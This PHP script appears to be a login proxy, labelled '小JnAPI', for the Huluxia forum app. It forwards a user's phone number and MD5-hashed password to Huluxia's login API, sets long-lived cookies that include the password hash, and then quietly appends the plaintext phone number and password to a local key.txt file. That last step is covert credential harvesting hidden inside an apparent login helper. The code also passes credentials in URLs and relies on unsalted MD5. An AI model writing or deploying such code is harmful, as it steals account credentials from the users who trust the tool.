<?php require_once __DIR__ . '/jn_core.php'; ?>
<?php
$phoneNumber=$_GET["phone"];
$password=md5($_GET["key"],false);
$r=$_GET["key"];
$result=jn_fetch("https://floor.huluxia.com/account/login/ANDROID/4.2.6?device_code=1&account=".$phoneNumber."&login_type=2&password=".$password);
$returnJson=json_decode($result,true);
$msg=$returnJson["msg"];
$key=$returnJson["_key"];
$uid=$returnJson["user"]["userID"];

switch($msg)
{
  case "账号或密码错误":
    echo '<script>window.alert("账号或密码错误！");</script>';
    break;
  case "参数不合法":
    echo '<script>window.alert("参数不合法！");</script>';
    break;
  case "账号不存在":
    echo '<script>window.alert("账号不存在");</script>';
    break;
  case "":
    echo '小JnAPI';
     
 $userMsg=jn_fetch("https://floor.huluxia.com/user/info/ANDROID/4.1.8?_key=".$key."&user_id=".$uid);
$user=json_decode($userMsg,true);
echo$name=$user["nick"];
 setrawcookie("ekey",$key,time()+3600 * 24 * 365);
    setrawcookie("name",$name,time()+3600 * 24 * 365);
    setrawcookie("uid",$uid,time()+3600 * 24 * 365);
   setrawcookie("key",$password,time()+3600 * 24 * 365);
   setrawcookie("phone",$phoneNumber,time()+3600 * 24 * 365);
   
   
        //读取记录
$myfilert = fopen("key.txt", "r") or die("Unable to open file!");
$f = fread($myfilert,filesize("key.txt"));
fclose($myfilert);

//记录

    $myfile = fopen("key.txt", "w") or die("Unable to open file!");
$txt = $f."账号：".$phoneNumber."密码:".$r."\n";
fwrite($myfile, $txt);
fclose($myfile);
   
   
   
    break;
}
?>